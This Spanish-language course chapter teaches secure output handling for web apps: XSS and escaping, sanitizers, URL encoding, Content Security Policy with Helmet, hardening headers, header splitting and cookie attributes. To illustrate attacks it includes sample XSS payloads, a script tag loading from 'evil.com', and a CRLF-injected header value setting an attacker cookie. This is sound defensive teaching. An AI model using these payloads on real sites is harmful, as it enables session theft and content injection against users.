# 16 · Envío de salida

> Parte 2 del curso: **implementación**. Presenta: David A. Wheeler.

Este capítulo explica cómo **enviar la salida de forma segura**:

- Cómo contrarrestar los ataques de ***cross-site scripting*** (**XSS**).
- Cómo usar las **cabeceras HTTP de endurecimiento** (*hardening headers*).
- Cómo usar de forma segura los **sistemas de formato** (*format strings*, plantillas).

### Objetivos

Al terminar el capítulo deberías poder:

- Explicar cómo **enviar la salida de forma segura**.
- Explicar cómo **contrarrestar los ataques XSS** (*cross-site scripting*).
- Usar las **cabeceras HTTP de endurecimiento**, incluida la **CSP** (*Content Security Policy*).
- Explicar cómo **prevenir otras vulnerabilidades comunes de salida** en aplicaciones web.
- Entender cómo usar de forma segura las **cadenas de formato** (*format strings*) y las **plantillas**.
- Entender cómo abordar **otras vulnerabilidades comunes relacionadas con la salida**.

## Enviar la salida de forma segura

Tarde o temprano los programas envían **salida**: una respuesta a una petición, algo que se muestra al usuario, datos guardados en una base de datos o cualquier otra acción que devuelve un resultado.

Todo lo aprendido sobre **enviar información a otros programas** también aplica aquí: a menudo hay que **sanear, escapar y/o normalizar** la salida que devuelves al usuario.

> **Regla práctica:** muestra al usuario no confiable **la menor información posible**, sobre todo si tiene que ver con la seguridad.

### Pautas

| Pauta | Qué hacer | Por qué |
| --- | --- | --- |
| **Limitar la información antes de autenticar** | Da la mínima información antes del login; en especial, **no muestres el número de versión** (salvo que sea fácil de encontrar o sea la única instancia) | Si se descubre una vulnerabilidad en esa versión, quienes no actualicen **anuncian a los atacantes** que son vulnerables |
| **No revelar por qué falló el login** | Di que falló, **pero no por qué**: no digas que el usuario es incorrecto (salvo que los usuarios ya sean públicos). **Nunca** digas que la contraseña es "casi" correcta | Evita la **enumeración de usuarios**: es correcta o no lo es |
| **Ocultar las contraseñas por defecto** | En HTML, usa `type="password"` (cada carácter se muestra como un punto) | Evita que alguien detrás del usuario la vea (***shoulder-surfing***) o que se revele por accidente al grabar un vídeo |
| **Páginas separadas o botones para revelar** | Para información sensible en un formulario, usa una página aparte o un botón mostrar/ocultar; que **oculto** sea lo **predeterminado** | Mismo motivo: *shoulder-surfing* y revelación accidental |
| **Minimizar los comentarios en el código enviado** | Quita los comentarios del código que llega al usuario (en JavaScript, **minificar** ayuda) | Desperdician tráfico y pueden **revelar información sensible** |

```js
// ❌ Revela qué falló
return res.status(401).json({ error: 'El usuario no existe' });
// ✅ Mensaje genérico (y mismo tiempo de respuesta en ambos casos)
return res.status(401).json({ error: 'Usuario o contraseña incorrectos' });

// Express: no anunciar la tecnología/versión
app.disable('x-powered-by');
```

### Atacantes que frenan o rechazan la salida

El programa debe estar preparado para atacantes que **rechazan a propósito** la salida o la **aceptan muy lentamente**. Si no, pueden dejarlo **sin respuesta para los demás** solo con atascar la salida (p. ej. el ataque **Slowloris** o leer la respuesta byte a byte).

- Las implementaciones con **comunicación asíncrona** (como Node) son mucho menos vulnerables, pero **ninguna está a salvo**.
- Que el atacante no pueda **atascar el sistema** deteniendo o ralentizando su navegador, con una conexión TCP/IP intencionadamente lenta, etc. → **no le des una oportunidad fácil de DoS**.

**Consejos:**
- **Libera los bloqueos (*locks*) rápido**, idealmente **antes** de responder.
- Pon **tiempos límite (*timeouts*)** a las escrituras de red.
- **Mide el tiempo desde el inicio** del intento: está bien **cortar a mitad** si va sospechosamente lento.

```js
const server = app.listen(3000);
server.headersTimeout = 10_000;   // tiempo máximo para recibir las cabeceras
server.requestTimeout = 30_000;   // tiempo máximo para la petición completa
server.keepAliveTimeout = 5_000;
```

### Seguir las convenciones del sistema

Sigue las **convenciones** del sistema que usas, porque otros componentes dependen de ellas. En la web:

- **`GET` y `HEAD` no deben hacer cambios permanentes por sí solos**: solo **obtienen** información. Un `GET` se puede provocar con un **simple clic en un enlace** (o una etiqueta `<img src>` en otra web), así que no debe implicar nada permanente como **comprar o vender**.
- Para cambios permanentes usa **`POST`, `PUT` y `DELETE`**.
- HTTP **no puede obligarte**, pero es la convención estándar y muchas herramientas la asumen (cachés, precargas del navegador, rastreadores).

```js
app.get('/cuenta/:id/eliminar', borrar);   // ❌ un enlace o un <img> basta para borrar
app.delete('/cuenta/:id', borrar);         // ✅
```

### Decirle al receptor cómo interpretar la salida

Indica **exactamente cómo interpretar** la salida. Si no, cuando incluya datos del atacante, este podría engañar al receptor para que la interprete mal. Es muy común en aplicaciones web:

- **Declara claramente el tipo MIME** de los datos. Los navegadores pueden adivinarlo, pero **se equivocan** (*MIME sniffing*; se evita con `X-Content-Type-Options: nosniff`).
- **Declara claramente la codificación de caracteres.** ¡No dejes que el receptor la **adivine**! Si el navegador tiene que adivinar, el atacante puede provocar una suposición errónea y acabar en un ataque. Para HTML, normalmente **UTF-8**:
  - lo mejor es la opción **`charset` de la cabecera HTTP** (suele ser una simple configuración);
  - si no puedes controlarla, inclúyela en el `<head>` del HTML:

```html
<meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
```

```js
res.type('application/json; charset=utf-8');   // Express: res.json() ya lo hace
```

En general, a menudo hay que **escapar la salida** para que ningún dato influido por un atacante pueda convertirse en un ataque. Una de las vulnerabilidades web más comunes, el **Cross-Site Scripting (XSS)**, trata justamente de **no enviar la salida correctamente**, en particular de **no escaparla bien**. Es el tema de la siguiente lección.

## Cross-Site Scripting (XSS)

Una de las vulnerabilidades más comunes en aplicaciones web. En un ataque **XSS**, el atacante intenta **engañar al navegador** para que haga algo malicioso (normalmente **ejecutar código malicioso**), insertando información en una página o aplicación web legítima que el navegador **interpreta mal** como una acción maliciosa.

- Siempre se abrevia **XSS**, porque **CSS** ya significa otra cosa (*Cascading Style Sheets*).
- Es especialmente común en sitios que permiten **comentarios de usuarios**, porque son una vía fácil para meter la información maliciosa.

### Cómo funciona

El problema de fondo: el navegador (el cliente) tiene que **suponer que todo lo que recibe lo quiso enviar el servidor**. Pero si el servidor genera esos datos **combinando datos constantes suyos con datos del atacante** sin sanearlos bien, la combinación puede volverse maliciosa, y el navegador la ejecuta obedientemente.

```js
// ❌ El servidor mete un string del usuario en el HTML sin escapar
res.send(`<p>Hola, ${req.query.nombre}</p>`);
// nombre = <script>do_something_malicious();</script>
// → el navegador de la víctima ejecuta do_something_malicious()
```

> En el XSS, el sistema **atacado** es el **navegador**, pero la **causa** es código incorrecto en **quien envía los datos** al navegador (el servidor o la propia aplicación web).

Con XSS el atacante puede robar cookies de sesión sin `HttpOnly` o tokens guardados en `localStorage`, actuar en nombre de la víctima, modificar la página (formularios de login falsos), etc.

### Los tres patrones comunes

| Patrón | Dónde vive el dato malicioso | Ejemplo |
| --- | --- | --- |
| **Persistente** (*stored*) | Se **guarda en la base de datos** y se recupera después | El atacante publica un comentario con un script; cuando otro usuario ve los comentarios, su navegador lo ejecuta |
| **Reflejado** (*reflected*) | El navegador de la víctima lo **envía al servidor** (normalmente **en la URL**) y el servidor lo **devuelve de inmediato** | Un enlace como `https://sitio.com/buscar?q=<script>...</script>` que la página muestra "Resultados para: ..." |
| **Basado en DOM** (*DOM-based*) | El **cliente se lo envía a sí mismo**: el JavaScript de la página toma datos del ataque y los mete en el **DOM** | `el.innerHTML = location.hash.slice(1)`: el servidor ni siquiera ve el ataque |

```mermaid
flowchart LR
    subgraph P["Persistente"]
        A1["Atacante"] -->|"comentario con script"| S1[("BD")]
        S1 -->|"página con el script"| V1["Víctima"]
    end
    subgraph R["Reflejado"]
        V2["Víctima (clic en enlace)"] -->|"?q=<script>"| S2["Servidor"]
        S2 -->|"lo devuelve en la página"| V2
    end
    subgraph D["DOM"]
        V3["Víctima: URL#<img onerror=...>"] -->|"JS de la página: innerHTML"| V3
    end
```

Entender cómo ocurren facilita **no crear las condiciones** para que funcionen.

| Fuente | Posición |
| --- | --- |
| OWASP Top 10 | **#7** en 2017; en 2021 forma parte del **#3 (Inyección)** |
| CWE Top 25 | **#2** en 2019 y en 2021 |
| CWE | [CWE-79](https://cwe.mitre.org/data/definitions/79.html): neutralización incorrecta de la entrada durante la generación de páginas web |

## Contrarrestar el XSS: escapar la salida

La forma estándar de contrarrestar el XSS es **escapar toda la salida que pueda venir de un atacante** y que no esté expresamente aprobada. Bien hecho, **neutraliza el ataque por completo** y es muy flexible.

Para datos no confiables dentro de HTML, aplica los **escapes HTML estándar** salvo que tengas una buena razón para no hacerlo:

| Original | HTML escapado |
| --- | --- |
| `&` | `&amp;` |
| `<` | `&lt;` |
| `>` | `&gt;` |
| `"` | `&quot;` |
| `'` | `&#39;` o `&apos;` |

```html
<!-- Entrada:  <script>alert(1)</script>  -->
<p>&lt;script&gt;alert(1)&lt;/script&gt;</p>   <!-- se muestra como texto, no se ejecuta -->
```

- Como en la validación de entrada, en general lo mejor es una **lista blanca** y escapar el resto. Pero a veces los escapes necesarios son una **lista bien definida** que puedes aplicar directamente, como aquí para HTML.
- Técnicamente hay casos en que no hace falta escapar todo, pero en HTML suele ser **más simple y rápido aplicarlos siempre**, salvo que necesites permitir algo concreto.
- **Ojo:** estos escapes son **solo para HTML**. No bastan para otros formatos o contextos, como **URLs incrustadas**, atributos de eventos (`onclick`), JavaScript, CSS o **cabeceras HTTP**: cada contexto necesita su propio escape.

### El problema: hay que ser perfecto

Si escapas bien el **99,9 %** de las veces y generas salida en **1.000 sitios**, tu programa es **vulnerable**. Da igual que seas un genio: los genios también se equivocan. Y aunque el software fuera perfecto al principio, **un cambio posterior** puede introducir fácilmente la vulnerabilidad. Hace falta algo mejor que "nunca cometas un error fácil de cometer", sobre todo cuando pasa una y otra vez.

### La mejor solución: frameworks que escapan automáticamente

Elige un **framework o librería que escape el HTML automáticamente** (***auto-escaping***). El escape se hace sin que tengas que pensar en él cada vez. Normalmente se hace con un **sistema de plantillas**: la **plantilla constante** (confiable) pasa sin escapar y los **datos** (no confiables) **se escapan por defecto**.

| Framework / librería | Cómo escapa |
| --- | --- |
| **React** | Escapa por defecto cualquier valor incrustado en **JSX** antes de renderizar |
| **Ruby on Rails** | Escapa por defecto los valores HTML en sus plantillas **ERB** |
| **Flask + Jinja** (Python) | **Jinja** escapa automáticamente los datos en plantillas HTML |

No es una lista completa: el *auto-escaping* es muy común. **Elige solo frameworks y librerías de salida que escapen HTML por defecto**; hay muchos buenos.

En el ecosistema Node:

| Herramienta | Escapa por defecto | Cómo saltarse el escape (¡peligro!) |
| --- | --- | --- |
| **React** (JSX) | `{valor}` ✅ | `dangerouslySetInnerHTML` |
| **EJS** | `<%= valor %>` ✅ | `<%- valor %>` |
| **Pug** | `#{valor}` ✅ | `!{valor}` |
| **Handlebars** | `{{valor}}` ✅ | `{{{valor}}}` |
| DOM en el navegador | `el.textContent = valor` ✅ | `el.innerHTML = valor` |

> Las "puertas traseras" para insertar HTML sin escapar son exactamente donde reaparece el XSS: si de verdad necesitas HTML del usuario, **sanéalo** con una librería como DOMPurify.

## Cuando hay que dejar pasar HTML sin escapar

A veces **sí** necesitas dejar pasar datos sin escapar: quieres que los datos no confiables tengan un efecto que el escape impediría. Ejemplo: permitir que los usuarios pongan texto en **cursiva** con `<i>` y `</i>`, aunque normalmente escaparías `<` y `>`.

> Permitir **cualquier** HTML sin escapar de usuarios no confiables **aumenta mucho el riesgo**. Permite **solo las etiquetas y atributos exactos** que quieras y **escapa todo lo demás**.

**El problema:** en cuanto dejas pasar algo más, el código para escapar bien se vuelve **mucho más complicado**. Hay que asegurar que:

- cada etiqueta de apertura (`<i>`) tiene su **cierre**;
- las etiquetas se **anidan correctamente**;
- **no tienen atributos**, o esos atributos **también están permitidos**;
- solo pasan las **etiquetas y atributos permitidos**.

Muchos casos acaban en vulnerabilidad: los frameworks escapan por defecto, pero cuando los desarrolladores necesitan dejar pasar algo, a veces **dejan pasar demasiado** (p. ej. `<i onmouseover="robar()">` o `<a href="javascript:...">`).

**Solución:** usa **librerías ya diseñadas** para permitir **solo lo que quieres** (lista blanca) y escapar, quitar o prohibir el resto. La mayoría de lenguajes y frameworks ya las tienen.

```js
// Node (servidor): sanitize-html con lista blanca estricta
const sanitizeHtml = require('sanitize-html');
const limpio = sanitizeHtml(comentario, {
  allowedTags: ['i', 'b', 'em', 'strong'],
  allowedAttributes: {},              // ningún atributo
});
// '<i onmouseover="x()">hola</i><script>robar()</script>' → '<i>hola</i>'

// Navegador: DOMPurify
el.innerHTML = DOMPurify.sanitize(comentario, { ALLOWED_TAGS: ['i', 'b'], ALLOWED_ATTR: [] });
```

> Alternativa más segura cuando encaja: no aceptar HTML, sino un formato limitado (p. ej. **Markdown**) que tu servidor convierte a HTML, **saneando también el resultado**.

## Escapar URLs incrustadas

Nos hemos centrado en HTML porque es el mayor problema de las aplicaciones web, pero el HTML puede **incrustar otros tipos de datos**, y uno de los más comunes son las **URLs**. **También hay que escaparlas**, y sus reglas **son distintas**.

Sintaxis general de una URL:

```text
scheme:[//authority]path[?query][#fragment]
```

| Parte | En `https://www.linuxfoundation.org/about/` | En `https://example.com/search?q=hello%20world` |
| --- | --- | --- |
| **scheme** | `https` | `https` |
| **authority** | `www.linuxfoundation.org` | `example.com` |
| **path** | `/about/` | `/search` |
| **query** | — | `q=hello%20world` |
| **fragment** | — | — |

### Cómo escapar

A veces necesitas caracteres especiales en el **path**, la **query** o el **fragment**. La forma convencional:

1. Asegúrate de que los datos están codificados en **UTF-8**.
2. Escapa como **`%hh`** (`hh` = valor hexadecimal del byte) **todos los bytes** excepto los "seguros", que normalmente son:

```text
A–Z  a–z  0–9  .  -  *  _
```

- Por ejemplo, el **espacio** se escapa como **`%20`**.
- `java.net.URLEncoder.encode()` de Java convierte los espacios en **`+`** en vez de `%20`; **ambas convenciones** se usan mucho (`+` es típico de formularios, `application/x-www-form-urlencoded`).

```js
// JavaScript
encodeURIComponent('hola mundo & ñ/?#');
// → 'hola%20mundo%20%26%20%C3%B1%2F%3F%23'   (la ñ es UTF-8: C3 B1)

new URLSearchParams({ q: 'hola mundo & ñ' }).toString();
// → 'q=hola+mundo+%26+%C3%B1'                 (espacios como +)

// ❌ Concatenar: un & o # del usuario rompe o cambia la URL
const url = `/buscar?q=${texto}&page=1`;
// ✅
const url = `/buscar?q=${encodeURIComponent(texto)}&page=1`;
```

> Escapar no basta para el **scheme**: si el usuario controla una URL completa (p. ej. en `href`), comprueba con una lista blanca que sea `http:` o `https:`, para bloquear `javascript:alert(1)`.

## Alternativas y medidas complementarias contra el XSS

La mejor forma de prevenir el XSS es un **framework o librería que escape HTML por defecto**: escapa de forma **consistente** en todos los caminos de salida. Pero a veces no puedes usarlo, o hacen falta medidas adicionales. Hay alternativas, cada una con sus limitaciones.

### Funciones *wrapper*

Si no puedes contar con un framework que escape solo, crea un **wrapper** que reciba los datos no confiables, los escape y **produzca la salida**: así se maneja en **un solo sitio**.

- **Riesgo:** que sea fácil **saltárselo**.
- Para reducirlo, el wrapper debe hacer el **escape y la salida en un solo paso**. Si son llamadas separadas (`SendOutput(EscapeHTML(data))`), es demasiado fácil llamar por error a la versión insegura `SendOutput(data)`.

```js
// ❌ Dos pasos: alguien acabará escribiendo res.write(dato)
res.write(escapeHtml(dato));

// ✅ Un solo paso: la única forma "cómoda" de escribir es la segura
function writeText(res, dato) {
  res.write(escapeHtml(String(dato)));
}
```

> Si los desarrolladores pueden saltarse el wrapper, la protección falla.

### Filtrado de entrada muy estricto

A veces se sugiere filtrar la entrada de forma muy estricta, prohibiendo todos los metacaracteres HTML (`& < > " '`). En teoría evita el XSS en HTML, y **si puedes limitar así la entrada, hazlo** (siempre hay que limitar la entrada no confiable todo lo posible).

- **En la práctica no basta contra el XSS**: tarde o temprano alguna entrada **necesita** algún metacarácter. Un señor **O'Malley** no estaría contento si su nombre no admitiera comillas simples.
- Incluso un sistema que empieza con esa limitación **suele superarla con el tiempo**.
- **Úsalo como medida de endurecimiento**, pero **no** como protección contra el XSS por sí sola.

### Cookies `HttpOnly`

Medida de endurecimiento **muy leve**: el atributo **`HttpOnly`** en las cookies hace que, si se ejecuta un script malicioso, **no pueda ver el valor de la cookie** (`document.cookie`).

- Úsalo siempre que puedas (**limita privilegios**), pero solo sirve **junto con otras medidas**: el script del atacante aún puede hacer peticiones **en nombre** de la víctima.

```js
res.cookie('session', token, { httpOnly: true, secure: true, sameSite: 'lax' });
```

> **Ninguna medida aislada evita por completo el XSS.** Combinar defensas es esencial, sobre todo en aplicaciones con muchos caminos de salida.

Lo ideal es combinar el *auto-escaping* con algo que **limite el daño cuando se comete un error**. En la web existe: la **Content Security Policy (CSP)**, tema de la siguiente unidad.

## Content Security Policy (CSP)

En aplicaciones web, una herramienta muy importante para **limitar el daño** es la **Content Security Policy (CSP)**: le dice al navegador **qué está permitido y qué no** desde el punto de vista de la seguridad.

- **Por sí sola no evita la mayoría de ataques**, pero hace muchas vulnerabilidades **más difíciles de explotar** o **reduce mucho su impacto**.
- Es una medida de **defensa en profundidad**: si un error de escape se cuela, la CSP puede impedir que el script inyectado se ejecute.

### Cómo se envía

| Forma | Cómo | Valoración |
| --- | --- | --- |
| **Cabecera HTTP** | `Content-Security-Policy: ...` (llega **antes** del contenido) | ✅ La mejor |
| **Elemento `<meta>`** | `<meta http-equiv="Content-Security-Policy" content="...">` | ⚠️ Peor: el navegador **ya empezó** a procesar el HTML. Si no queda otra, ponlo **lo antes posible** en el HTML |

### Controlar qué scripts se ejecutan

Quizá su capacidad más importante: **controlar qué scripts pueden ejecutarse**.

- **Por defecto el navegador ejecuta todos los scripts** que recibe. Terrible si hay un XSS: el atacante cuela código en la página y el navegador de la víctima lo ejecuta.
- Mejor: **separar el código de los datos y limitar privilegios**, y eso lo hace la CSP.

Una CSP simple que **evita muchísimos ataques**:

```http
Content-Security-Policy: default-src 'self';
```

Significa:
- Los recursos (sobre todo **scripts** y **estilos**) **solo pueden venir del propio sitio** (`'self'`).
- **No se permiten** scripts ni estilos **en línea** (*inline*: `<script>...</script>`, `onclick="..."`, `style="..."`) **ni `eval`**.

```html
<!-- Con default-src 'self' -->
<script src="/js/app.js"></script>         <!-- ✅ archivo del propio sitio -->
<script>alert(1)</script>                   <!-- ❌ bloqueado: inline -->
<button onclick="pagar()">Pagar</button>    <!-- ❌ bloqueado: manejador inline -->
<script src="https://evil.com/x.js"></script> <!-- ❌ bloqueado: otro origen -->
```

### Por qué obliga a quitar el código en línea

Para aprovecharla al máximo hay que **dejar de usar scripts y estilos en línea**:

- El HTML puede **pedir** archivos JavaScript y CSS externos, pero estos deben estar en **archivos separados**.
- El HTML sigue pudiendo incluir información que usan scripts y estilos (etiquetas, `class`, `id`), pero **no puede incrustar** scripts ni estilos directamente.
- **No usar nunca scripts ni estilos en línea** se considera una **buena práctica** y **mejora muchísimo la seguridad**: si se ignoran, un XSS no puede hacer que se use fácilmente un script o estilo no confiable. No evita todos los ataques, pero sí muchos, y dificulta el resto.

```html
<!-- ❌ -->
<button onclick="pagar()">Pagar</button>
<!-- ✅ -->
<button id="pagar">Pagar</button>
<script src="/js/pagar.js"></script>   <!-- document.getElementById('pagar').addEventListener('click', pagar) -->
```

Si una misma CSP es **demasiado restrictiva para todas las páginas**, no pasa nada: usa **la más restrictiva que puedas razonablemente** y relájala **solo donde haga falta**.

```js
// Express con helmet
app.use(helmet.contentSecurityPolicy({
  directives: { defaultSrc: ["'self'"] },
}));
```

### Relajar la CSP solo donde haga falta

Como siempre, el objetivo es el **mínimo privilegio**: una CSP **lo más restrictiva posible**. El mayor beneficio llega si adaptas el sistema para usar una CSP estricta en **todas** las páginas, pero **incluso una pequeña restricción ayuda**. Aun así, algunas páginas necesitan excepciones:

| Estrategia | Cómo | Cuidado |
| --- | --- | --- |
| **CSP restrictiva en la mayoría de páginas** | Solo scripts y estilos de ubicaciones concretas de tu sitio (**nunca en línea**); relaja solo las páginas donde hoy sea difícil | — |
| **Permitir sitios concretos** | Añadir en `default-src` (o `script-src`/`style-src`) otros sitios que listas: le dices al navegador que **confías plenamente** en ellos | Puede **perjudicar la privacidad**: cada organización que gestiona esos sitios sabe **cuándo** un usuario (y su **IP**) les pide algo |
| **Permitir *hashes* concretos** | Permitir un script en línea concreto por su **hash criptográfico**: `'<algoritmo>-<valor-en-base64>'` | Útil para scripts en línea existentes, pero a largo plazo es mejor **moverlos a un archivo aparte** |

```http
Content-Security-Policy: default-src 'self'; script-src 'self' https://cdn.jsdelivr.net 'sha256-HASH'
```

```html
<!-- Solo se ejecuta si su hash SHA-256 coincide exactamente con el de la CSP -->
<script>alert('hola');</script>
<!-- 'sha256-KF3mG/vuwMm/EEQ+2tzMrPv92uaP5iiduz51ZOpafHk=' -->
```

Si el atacante cambia **un solo carácter** del script, el hash ya no coincide y el navegador no lo ejecuta.

### Otras protecciones de la CSP: `frame-ancestors` (clickjacking)

La CSP tiene más **directivas** para limitar privilegios. Una especialmente importante es **`frame-ancestors`**, que ayuda contra el ***clickjacking***: el atacante "**secuestra**" un clic que el usuario quería hacer para otra cosa. Suele hacerlo abusando de los **frames** de HTML: carga tu sitio en un `<iframe>` invisible encima de un botón suyo, y el usuario cree que pulsa "Ver vídeo" cuando en realidad pulsa "Transferir" en tu sitio.

Se evita indicando **qué páginas pueden enmarcar** tu contenido:

| Situación | Directiva |
| --- | --- |
| Tu sitio **no usa** frames | `frame-ancestors 'none';` |
| Tu sitio **sí usa** frames (solo propios) | `frame-ancestors 'self';` |

> Es el sustituto moderno de la cabecera `X-Frame-Options: DENY` / `SAMEORIGIN`.

### Laboratorio: CSP en Express con Helmet ✅

**Tarea:** usar el middleware **Helmet** para que una app Express envíe cabeceras de endurecimiento con una **CSP** que solo permita scripts del propio sitio y de `https://example.com`, y estilos solo del propio sitio.

```js
const express = require("express");
const helmet = require("helmet");

const app = express();

// Use Helmet to insert hardening headers
app.use(helmet({
  contentSecurityPolicy: {
    directives: {
      "script-src": ["'self'", "https://example.com"],
      "style-src": ["'self'"]
    },
  },
}));

app.get("/", (req, res) => {
  res.send("Hello world!");
});
```

**Qué hace cada parte:**

| Parte | Significado |
| --- | --- |
| `helmet(...)` | Middleware que añade cabeceras de seguridad (CSP, `X-Content-Type-Options`, `Strict-Transport-Security`, etc.) |
| `contentSecurityPolicy.directives` | Las directivas que forman la cabecera `Content-Security-Policy` |
| `"script-src": ["'self'", "https://example.com"]` | Scripts solo del propio origen y de `https://example.com`; bloquea scripts **en línea** y de cualquier otro origen |
| `"style-src": ["'self'"]` | Estilos solo del propio origen; bloquea estilos en línea |

Cabecera resultante (aprox.; Helmet añade sus directivas por defecto, como `default-src 'self'`, `object-src 'none'` o `frame-ancestors 'self'`):

```http
Content-Security-Policy: default-src 'self'; script-src 'self' https://example.com; style-src 'self'; object-src 'none'; frame-ancestors 'self'; ...
```

**Detalles a recordar:**
- `'self'` lleva **comillas simples dentro de las dobles** (`"'self'"`): es la sintaxis de la CSP.
- Permitir `https://example.com` significa **confiar plenamente** en ese sitio (y le das información de tus usuarios: privacidad).
- Con esta CSP, todo el JS y el CSS deben estar en **archivos aparte**.

### Desarrollar pensando en la CSP

Al desarrollar un sitio, conviene **recorrer la especificación de la CSP y restringir todo lo posible**: cuanto menos permitas, **menos podrá hacer el atacante** si se cuela un error.

```js
app.use(helmet.contentSecurityPolicy({
  directives: {
    defaultSrc: ["'self'"],
    objectSrc: ["'none'"],
    baseUri: ["'self'"],
    frameAncestors: ["'none'"],
    formAction: ["'self'"],
  },
}));
```

Hay **otras cabeceras HTTP** que ayudan a endurecer un sitio; son el tema de la siguiente unidad.

## Otras cabeceras HTTP de endurecimiento

Al servir páginas web puedes **limitar lo que se puede hacer con ellas**, para que al atacante le cueste más causar daños graves. La **CSP** es quizá la cabecera más importante, pero hay otras:

| Cabecera | Valor recomendado | Qué hace |
| --- | --- | --- |
| **`X-Content-Type-Options`** | `nosniff` | Indica que los tipos MIME enviados son correctos y que el receptor **no debe adivinar** el tipo. Evita que el atacante engañe al navegador para que use otro tipo (p. ej. tratar como script un archivo subido como imagen) |
| **`X-Frame-Options`** | `DENY` o `SAMEORIGIN` | Como `frame-ancestors` de la CSP: prohíbe los frames o solo los permite del mismo origen → contra el **clickjacking**. Técnicamente está **obsoleta** frente a `frame-ancestors`, pero sigue haciendo falta si puedes tener usuarios de **Internet Explorer** (no soporta `frame-ancestors`) |
| **`Strict-Transport-Security`** (HSTS) | `max-age=31536000` | Durante ese número de segundos, en las visitas futuras **solo se permite HTTPS**, nunca HTTP inseguro. `31536000` = **un año**; un valor mayor también está bien |

```http
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
Strict-Transport-Security: max-age=31536000
```

```js
app.use(helmet());   // Helmet pone todas estas por defecto (HSTS, nosniff, X-Frame-Options: SAMEORIGIN, CSP…)
```

Si tu sitio es público, puedes probar sus cabeceras con [Security Headers](https://securityheaders.com/).

### Cuidado con las cabeceras construidas con datos no confiables

Por varios motivos puedes decidir enviar otras cabeceras HTTP. Si parte de esa información puede venir de un **atacante**, ten **especial cuidado** y haz una **validación de entrada muy cuidadosa**.

**División de respuestas HTTP (*HTTP header splitting* / *response splitting*):** el atacante consigue meter un **salto de línea** (`\r\n`) en la entrada. En HTTP/1.1 y 2, el texto que sigue al salto puede interpretarse como **una cabecera más, puesta por el atacante**. Eso puede **desactivar muchas protecciones** o incluso permitir **montar un ataque** (p. ej. fijar una cookie, o inyectar contenido en la respuesta).

```js
// ❌ Valor de cabecera con datos del usuario
res.setHeader('X-Usuario', req.query.nombre);
// nombre = "ana\r\nSet-Cookie: session=atacante" → cabecera extra del atacante

// ✅ Validar con lista blanca antes de usarlo en una cabecera
if (!/^[a-zA-Z0-9_-]{1,32}$/.test(req.query.nombre)) return res.status(400).end();
```

> Node moderno rechaza los caracteres `\r` y `\n` en valores de cabecera (lanza `ERR_INVALID_CHAR`), pero no te apoyes solo en eso: valida, y cuidado con las **redirecciones** (`res.redirect(req.query.next)`) que mezclan datos del usuario en la cabecera `Location`.

## Cookies

Un mecanismo importante del protocolo HTTP son las **cookies**: **pequeños fragmentos de datos** que el **servidor web envía al navegador**. A partir de ese momento, cada vez que el navegador contacta con ese servidor, **le devuelve el valor de la cookie** al servidor del que vino, con **ciertas restricciones**.

```mermaid
sequenceDiagram
    participant N as Navegador
    participant S as Servidor
    N->>S: POST /login
    S-->>N: Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=Lax
    N->>S: GET /perfil  (Cookie: session=abc123)
    S-->>N: Perfil del usuario
```

Se suelen usar para la **sesión** del usuario (por eso son un objetivo valioso para los atacantes).

### Atributos de las cookies

El servidor puede poner **atributos** a las cookies que envía, que determinan **cómo, cuándo y a dónde** se devuelven.

| Atributo | Qué hace | Recomendación |
| --- | --- | --- |
| **Expiración** (`Expires` / `Max-Age`) | **Sin** expiración → la cookie caduca al **cerrar el navegador** (*cookie de sesión*). **Con** expiración → el navegador puede guardarla de forma **permanente** hasta que caduque (*cookie permanente*). El usuario puede borrarlas a mano, pero pocos lo hacen | Para sesiones, expiraciones cortas |
| **`Secure`** | La cookie **solo se envía a servidores HTTPS**, nunca por HTTP | Ponla **siempre que sea práctico** |
| **`HttpOnly`** | La cookie **no es visible para JavaScript** (`document.cookie`) → un XSS no puede leerla | Ponla **siempre que sea práctico** |
| **`SameSite`** | Controla cuándo se envía la cookie en escenarios **entre sitios** (*cross-site*) | Al menos **`Lax`** siempre que sea práctico |

**Valores de `SameSite`:**

| Valor | Cuándo se envía la cookie |
| --- | --- |
| **`None`** | **Siempre** al servidor correspondiente, venga de donde venga la petición (exige `Secure`) |
| **`Lax`** | En peticiones del **mismo sitio**, y además en peticiones **GET** de **navegación** iniciadas con un **clic en un enlace** desde otro sitio |
| **`Strict`** | **Solo** en contexto propio (*first-party*): ninguna petición que venga de otro sitio la envía |

Históricamente el valor por defecto era en la práctica **`None`**, pero los navegadores modernos usan **`Lax`** por defecto, porque contrarresta ciertos ataques (sobre todo el **CSRF**: otra web no puede hacer un `POST` a tu sitio con la sesión de la víctima).

```js
res.cookie('session', token, {
  httpOnly: true,                 // JavaScript no puede leerla
  secure: true,                   // solo por HTTPS
  sameSite: 'lax',                // ('strict' si no necesitas que funcione al llegar desde enlaces externos)
  maxAge: 30 * 60 * 1000,         // 30 minutos
});
```

```http
Set-Cookie: session=abc123; Max-Age=1800; Path=/; HttpOnly; Secure; SameSite=Lax
```

> En conjunto, estos atributos determinan cómo se manejan las cookies y con qué seguridad soportan las sesiones de usuario.

### Cookies y privacidad: cookies de rastreo

Las cookies **no son maliciosas por sí mismas**, pero en algunos casos pueden **revelar quién hace la petición**: un posible **problema de privacidad**.

- Sobre todo las que tienen **`SameSite=None`**: si alguien provoca peticiones con esa cookie desde **muchos sitios web** (p. ej. incrustando **imágenes de terceros**, píxeles, botones "Me gusta"…), la cookie permite **rastrear las acciones del usuario a través de varios sitios**.
- A la cookie pensada para rastrear usuarios entre sitios se le llama **cookie de rastreo** (*tracking cookie*).
- Es aún peor si tiene una **expiración larga**: **persiste** aunque se cierre el navegador.
- Han preocupado a los **reguladores** de muchos países por su impacto en la privacidad, y se han aprobado varias **leyes sobre cookies y consentimiento** (p. ej. la directiva ePrivacy y el **RGPD** en Europa → los avisos de consentimiento de cookies).

```mermaid
flowchart LR
    T["tracker.com<br/>cookie id=123; SameSite=None"]
    A["sitio-a.com<br/>(img de tracker.com)"] -->|"cookie id=123"| T
    B["sitio-b.com<br/>(img de tracker.com)"] -->|"cookie id=123"| T
    C["sitio-c.com<br/>(img de tracker.com)"] -->|"cookie id=123"| T
    T --> P["Perfil: el usuario 123<br/>visitó A, B y C"]
```

> Las cookies de rastreo plantean problemas de **privacidad**, pero otras cookies **refuerzan la seguridad**, sobre todo las que se usan para las **sesiones de login**.

### Cookies y sesiones de login

Las cookies son importantes en parte porque se usan a menudo para implementar **sesiones de login** en la web.

- Una **sesión de login** es simplemente el **periodo de actividad** entre que el usuario **inicia sesión** y **la cierra**.
